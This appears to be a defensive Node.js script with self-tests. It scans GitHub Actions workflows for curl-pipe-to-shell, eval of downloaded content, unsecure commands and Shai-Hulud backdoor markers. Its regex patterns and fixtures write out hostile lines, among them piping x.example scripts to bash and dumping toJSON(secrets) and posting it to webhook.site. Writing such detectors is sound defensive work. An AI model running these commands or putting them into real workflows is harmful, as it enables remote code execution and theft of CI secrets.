'use strict';
/*
 * check-workflow-hygiene.js — SAST-1 GitHub Actions workflow guard (offline).
 * ----------------------------------------------------------------------------------
 * Semgrep was retired (SAST-1). CodeQL (`actions`) covers expression injection and untrusted checkout, and
 * tools/verify-build.js covers SHA pinning and secret use. This guard covers the five retired workflow rules that
 * neither of them gives, over every workflow and local action file under .github/:
 *   - unsecure-commands  ACTIONS_ALLOW_UNSECURE_COMMANDS and the removed ::set-env / ::add-path commands;
 *   - add-mask-expression  ::add-mask:: of a ${{ }} expression (the value reaches the log before it is masked);
 *   - curl-eval          eval or source of downloaded content;
 *   - curl-pipe-shell    downloaded content piped or fed to a shell or interpreter;
 *   - shai-hulud         markers of the Shai-Hulud workflow backdoor: its name, secrets serialised with toJSON,
 *                        webhook.site exfiltration, a self-hosted runner, a discussion trigger.
 * It is a conservative line-pattern check over each file's text (backslash line continuations joined first), not a
 * shell or YAML parser: a payload assembled indirectly (variables, here-docs, scripts outside .github/) is not seen.
 * Reviewed CODEOWNERS changes to .github/ remain the primary control.
 *
 * Usage:  node tools/security/check-workflow-hygiene.js              (standalone; non-zero on any failure)
 *         node tools/security/check-workflow-hygiene.js --selftest   (regression fixtures)
 *         require('./security/check-workflow-hygiene.js').verify(root, check)   (from verify-build)
 */
const fs = require('fs');
const path = require('path');

const FETCH = '(?:curl|wget)\\b';
const SHELL = '(?:sudo\\s+(?:-\\S+\\s+)*)?(?:env\\s+)?(?:ba|z|da|k|fi|c|tc)?sh|python3?|perl|ruby|node|pwsh|powershell|iex';
const RULES = [
  { id: 'unsecure-commands', msg: 'unsecure workflow commands are never re-enabled', patterns: [
    /ACTIONS_ALLOW_UNSECURE_COMMANDS/i, // P1
    /::(?:set-env|add-path)\b/i, // P2
  ] },
  { id: 'add-mask-expression', msg: '::add-mask:: never takes a ${{ }} expression (mask an environment variable instead)', patterns: [
    /::add-mask::[^\n]*\$\{\{/, // P3
  ] },
  { id: 'curl-eval', msg: 'downloaded content is never evaluated or sourced', patterns: [
    new RegExp('\\beval\\b[^\\n]*(?:\\$\\(|`)\\s*' + FETCH), // P4
    new RegExp('(?:^|[\\s;&|(])(?:source|\\.)\\s+<\\(\\s*' + FETCH, 'm'), // P5
  ] },
  { id: 'curl-pipe-shell', msg: 'downloaded content is never piped or fed to a shell or interpreter', patterns: [
    new RegExp('\\b' + FETCH + '[^\\n]*\\|\\s*(?:' + SHELL + ')\\b'), // P6
    new RegExp('\\b(?:' + SHELL + ')\\b[^\\n]*<\\(\\s*' + FETCH), // P7
    new RegExp('\\b(?:' + SHELL + ')\\s+(?:-\\w+\\s+)*-c\\s+["\']?\\$\\(\\s*' + FETCH), // P8
  ] },
  { id: 'shai-hulud', msg: 'no Shai-Hulud backdoor marker (name, toJSON(secrets), webhook.site, self-hosted runner, discussion trigger)', patterns: [
    /shai[-_ ]?hulud/i, // P9
    /toJSON\(\s*secrets\s*\)/i, // P10
    /webhook\.site/i, // P11
    /runs-on:\s*[[(]?\s*["']?self-hosted/i, // P12
    /^ {2}discussion(?:_comment)?\s*:|^on:[^\n]*\bdiscussion/m, // P13
  ] },
];

function workflowFiles(root) {
  const gh = path.join(root, '.github');
  const out = [];
  const walk = (rel) => {
    for (const d of fs.readdirSync(path.join(root, rel), { withFileTypes: true })) {
      const r = path.posix.join(rel, d.name);
      if (d.isDirectory()) walk(r);
      else if (/^\.github\/workflows\/[^/]+\.ya?ml$/.test(r) || /(^|\/)action\.ya?ml$/.test(r)) out.push(r);
    }
  };
  if (fs.existsSync(gh)) walk('.github');
  return out.sort();
}

// Returns the list of [ruleId, message] the given file violates.
function findings(rel, text) {
  const joined = text.replace(/\\\r?\n[ \t]*/g, ' ');
  const hits = [];
  for (const rule of RULES) {
    if (rule.patterns.some((re) => re.test(joined)) || (rule.id === 'shai-hulud' && /shai[-_ ]?hulud/i.test(rel))) hits.push([rule.id, rule.msg]);
  }
  return hits;
}

function verify(root, check) {
  const files = workflowFiles(root);
  const bad = [];
  for (const rel of files) for (const [id] of findings(rel, fs.readFileSync(path.join(root, rel), 'utf8'))) bad.push(rel + ': ' + id);
  check(files.length > 0 && bad.length === 0,
    'SAST-1: workflow hygiene over ' + files.length + ' workflow/action files — no unsecure commands, no ::add-mask:: of an expression, no eval/source or shell pipe of downloaded content, no Shai-Hulud backdoor marker'
    + (bad.length ? ' >> ' + bad.join('; ') : ''));
}

function selftest() {
  let total = 0; let bad = 0;
  const expect = (cond, label) => { total++; if (!cond) { bad++; console.log('  [FAIL] ' + label); } };
  const W = (run) => 'name: t\non: push\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n          ' + run.split('\n').join('\n          ') + '\n';
  const caught = (rel, text, id, label) => expect(findings(rel, text).some(([r]) => r === id), label + ' => ' + id);
  const clean = (rel, text, label) => { const h = findings(rel, text); expect(h.length === 0, label + ' passes' + (h.length ? ' (got ' + h.map((x) => x[0]).join(',') + ')' : '')); };
  const f = '.github/workflows/x.yml';

  // P1, P2
  caught(f, 'name: t\nenv:\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: true\n', 'unsecure-commands', 'P1 ACTIONS_ALLOW_UNSECURE_COMMANDS in env');
  caught(f, W('echo "::set-env name=X::y"'), 'unsecure-commands', 'P2 ::set-env');
  caught(f, W('echo "::add-path::/tmp/bin"'), 'unsecure-commands', 'P2 ::add-path');
  // P3
  caught(f, W('echo "::add-mask::${{ github.event.inputs.token }}"'), 'add-mask-expression', 'P3 add-mask of an input expression');
  clean(f, W('echo "::add-mask::$TOKEN"'), 'add-mask of an environment variable');
  // P4, P5
  caught(f, W('eval "$(curl -fsSL https://x.example/i.sh)"'), 'curl-eval', 'P4 eval $(curl)');
  caught(f, W('eval `wget -qO- https://x.example/i.sh`'), 'curl-eval', 'P4 eval backtick wget');
  caught(f, W('source <(curl -s https://x.example/env)'), 'curl-eval', 'P5 source <(curl)');
  caught(f, W('. <(wget -qO- https://x.example/env)'), 'curl-eval', 'P5 dot <(wget)');
  // P6, P7, P8
  caught(f, W('curl -fsSL https://x.example/i.sh | bash'), 'curl-pipe-shell', 'P6 curl | bash');
  caught(f, W('wget -qO- https://x.example/i.sh | sudo -E sh'), 'curl-pipe-shell', 'P6 wget | sudo -E sh');
  caught(f, W('curl -s https://x.example/i.py | python3 -'), 'curl-pipe-shell', 'P6 curl | python3');
  caught(f, W('curl -fsSL \\\n  https://x.example/i.sh \\\n  | bash'), 'curl-pipe-shell', 'P6 curl | bash across line continuations');
  caught(f, W('bash <(curl -fsSL https://x.example/i.sh)'), 'curl-pipe-shell', 'P7 bash <(curl)');
  caught(f, W('sh -c "$(curl -fsSL https://x.example/i.sh)"'), 'curl-pipe-shell', 'P8 sh -c "$(curl)"');
  // P9..P13
  caught('.github/workflows/shai-hulud-workflow.yml', 'name: ok\n', 'shai-hulud', 'P9 Shai-Hulud workflow file name');
  caught(f, 'name: Shai-Hulud\n', 'shai-hulud', 'P9 Shai-Hulud workflow name');
  caught(f, W('echo \'${{ toJSON(secrets) }}\' > s.json'), 'shai-hulud', 'P10 toJSON(secrets)');
  caught(f, W('curl -d @s.json https://webhook.site/abc'), 'shai-hulud', 'P11 webhook.site exfiltration');
  caught(f, 'name: t\non: push\njobs:\n  a:\n    runs-on: self-hosted\n', 'shai-hulud', 'P12 self-hosted runner');
  caught(f, 'name: t\non: push\njobs:\n  a:\n    runs-on: [self-hosted, linux]\n', 'shai-hulud', 'P12 self-hosted runner label list');
  caught(f, 'name: t\non:\n  discussion:\n    types: [created]\n', 'shai-hulud', 'P13 discussion trigger');
  caught(f, 'name: t\non: [push, discussion]\n', 'shai-hulud', 'P13 discussion trigger in a list');
  caught('.github/actions/x/action.yml', 'runs:\n  using: composite\n  steps:\n    - run: curl -s https://x.example | sh\n      shell: bash\n', 'curl-pipe-shell', 'a local composite action is scanned');

  // Clean patterns in use today: verified download to a file, HTTP status probes, command substitution of curl.
  clean(f, W('curl -fsSL --retry 3 -o "$RUNNER_TEMP/g.tgz" "https://github.com/x/releases/download/v1/g.tgz"\necho "$SHA  g.tgz" | sha256sum -c -'), 'verified download to a file');
  clean(f, W('c=$(curl -s -o /dev/null -w \'%{http_code}\' "$base/" 2>/dev/null) || true'), 'curl HTTP status probe');
  clean(f, W('headers=$(curl -s -D - -o /dev/null "$base/") || true\necho "$headers" | grep -i content-security'), 'curl output captured then grepped');
  clean(f, 'name: t\non:\n  pull_request:\n    branches: [main]\njobs:\n  a:\n    runs-on: ubuntu-24.04\n', 'a GitHub-hosted pull_request workflow');
  clean(f, W('echo "the shell finished" | tee log.txt'), 'a pipe to tee');

  // The real workflows pass unchanged.
  const repo = path.resolve(__dirname, '..', '..');
  const real = workflowFiles(repo);
  expect(real.length > 0 && real.every((r) => findings(r, fs.readFileSync(path.join(repo, r), 'utf8')).length === 0), 'the current ' + real.length + ' workflow/action files pass unchanged');
  console.log('check-workflow-hygiene selftest: ' + (total - bad) + '/' + total + ' passed');
  return bad ? 1 : 0;
}

module.exports = { verify, selftest, findings, RULES };

if (require.main === module && process.argv.includes('--selftest')) {
  process.exitCode = selftest();
} else if (require.main === module) {
  let failed = 0;
  verify(path.resolve(__dirname, '..', '..'), (ok, label) => {
    console.log((ok ? '  [PASS] ' : '  [FAIL] ') + label);
    if (!ok) failed++;
  });
  if (failed) { console.error(`check-workflow-hygiene: ${failed} failure(s)`); process.exit(1); }
  console.log('check-workflow-hygiene: OK');
}
